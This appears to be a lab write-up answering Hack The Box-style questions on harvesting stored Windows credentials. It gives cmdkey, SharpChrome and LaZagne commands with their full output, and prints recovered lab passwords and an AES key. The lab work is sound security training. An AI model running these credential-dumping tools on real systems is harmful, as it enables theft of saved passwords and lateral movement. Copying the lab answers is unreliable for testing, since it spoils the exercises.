There are many other techniques we can use to potentially obtain credentials on a Windows system. This section will not cover every possible scenario, but we will walk through the most common scenarios.

---

## Cmdkey Saved Credentials

#### Listing Saved Credentials

The [cmdkey](https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/cmdkey) command can be used to create, list, and delete stored usernames and passwords. Users may wish to store credentials for a specific host or use it to store credentials for terminal services connections to connect to a remote host using Remote Desktop without needing to enter a password. This may help us either move laterally to another system with a different user or escalate privileges on the current host to leverage stored credentials for another user.


question
```bash
 Using the techniques covered in this section, retrieve the sa password for the SQL01.inlanefreight.local user account.

```


answer

```bash
C:\Tools>.\SharpChrome.exe logins /unprotect
```

```output


  __                 _
 (_  |_   _. ._ ._  /  |_  ._ _  ._ _   _
 __) | | (_| |  |_) \_ | | | (_) | | | (/_
                |
  v1.11.1


[*] Action: Chrome Saved Logins Triage


[*] Triaging Chrome Logins for current user


[*] AES state key file : C:\Users\jordan\AppData\Local\Google\Chrome\User Data\Local State
[*] AES state key      : A2B540BBAEFEC5502FA48ABCF11B60D6FC1BA5186EBCB5ED8B6599972D685B48



SharpChrome completed in 00:00:00.5090575

C:\Tools>python2.7 keepass2john.py ILFREIGHT_Help_Desk.kdbx
'python2.7' is not recognized as an internal or external command,
operable program or batch file.

C:\Tools>.\lazagne.exe all

|====================================================================|
|                                                                    |
|                        The LaZagne Project                         |
|                                                                    |
|                          ! BANG BANG !                             |
|                                                                    |
|====================================================================|


########## User: jordan ##########

------------------- Winscp passwords -----------------

[+] Password found !!!
URL: transfer.inlanefreight.local
Login: root
Password: Summer2020!
Port: 22

------------------- Dbvis passwords -----------------

[+] Password found !!!
Name: SQL01.inlanefreight.local
Driver:
          SQL Server (Microsoft JDBC Driver)

Host: localhost
Login: sa
Password: S3cret_db_p@ssw0rd!
Port: 1433


[+] 2 passwords have been found.
For more information launch it again with the -v option

elapsed time = 6.18799996376
```


```output
 Which user has credentials stored for RDP access to the WEB01 host?
```

answer
```bash
C:\Users\htb-student>cmdkey /list

Currently stored credentials:

    Target: Domain:target=WEB01
    Type: Domain Password
    User: amanda

```

question 3
```output
Find and submit the password for the root user to access https://vc01.inlanefreight.local/ui/login

```

answer

```bash
PS C:\tools> .\SharpChrome.exe logins /unprotect

  __                 _
 (_  |_   _. ._ ._  /  |_  ._ _  ._ _   _
 __) | | (_| |  |_) \_ | | | (_) | | | (/_
                |
  v1.11.1


[*] Action: Chrome Saved Logins Triage


[*] Triaging Chrome Logins for current user


[*] AES state key file : C:\Users\htb-student\AppData\Local\Google\Chrome\User Data\Local State
[*] AES state key      : D72790F4972C4D5700D8D2ED50D21850A3429373534ED938EB009219A51A0479

[X] Error : 0

---  Credential (Path: C:\Users\htb-student\AppData\Local\Google\Chrome\User Data\Default\Login Data) ---

file_path,signon_realm,origin_url,date_created,times_used,username,password
C:\Users\htb-student\AppData\Local\Google\Chrome\User Data\Default\Login Data,https://vc.inlanefreight.local/,https://vc
.inlanefreight.local/ui/login,5/26/2021 12:09:51 PM,13266529791618996,root,"?U?1`?l}?????A
?"
C:\Users\htb-student\AppData\Local\Google\Chrome\User Data\Default\Login Data,http://vc01.inlanefreight.local:443/,http:
//vc01.inlanefreight.local:443/login.html,8/7/2021 6:33:01 PM,13272859981246714,root,ILVCadm1n1qazZAQ!


```

so the answer is

```bash
ILVCadm1n1qazZAQ!
```

question 4

```bash
Enumerate the host and find the password for ftp.ilfreight.local
```

answer
```bash
PS C:\tools> .\lazagne.exe all

|====================================================================|
|                                                                    |
|                        The LaZagne Project                         |
|                                                                    |
|                          ! BANG BANG !                             |
|                                                                    |
|====================================================================|


########## User: htb-student ##########

------------------- Winscp passwords -----------------

[+] Password found !!!
URL: ftp.ilfreight.local
Login: root
Password: Ftpuser!
Port: 22

```

